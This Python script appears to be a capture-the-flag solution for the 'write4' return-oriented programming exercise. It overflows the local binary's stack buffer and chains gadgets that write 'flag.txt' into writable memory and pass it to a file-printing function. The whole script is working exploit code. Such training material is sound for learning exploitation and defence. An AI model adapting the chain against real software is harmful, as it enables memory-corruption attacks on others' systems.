import subprocess

proc = subprocess.Popen(['./write4'], stdin=subprocess.PIPE, stdout=subprocess.PIPE)
print(proc.stdout.read1().decode())

print(f'sudo gdb ./split --ex \'attach {proc.pid}\' --ex \'b *0x400690\' --ex \'layout asm\' --ex \'layout regs\' --ex \'b *0x400620\'')
input("t:")

def long(v):
    return v.to_bytes(length=8, byteorder='little')

def get_write_8_bytes(target, data):
    write_payload = long(0x400690)  # pop r14 ; pop r15 ; ret 
    write_payload += long(target)
    write_payload += data
    write_payload += long(0x400628) # mov qword ptr [r14], r15 ; ret 
    return write_payload

payload = b'A' * 40
# 0x601038 -> string write address
payload += get_write_8_bytes(0x601038, b'flag.txt')

# pop rdi ret
payload += long(0x400693)
payload += long(0x601038)

# pop rbp ; ret
payload += long(0x400588)
payload += long(0x601020)
payload += long(0x4007d3)

proc.stdin.write(payload)
proc.stdin.flush()

for line in proc.stdout:
    print(line.decode())

status = proc.wait()
proc.stdin.close()

print(status)

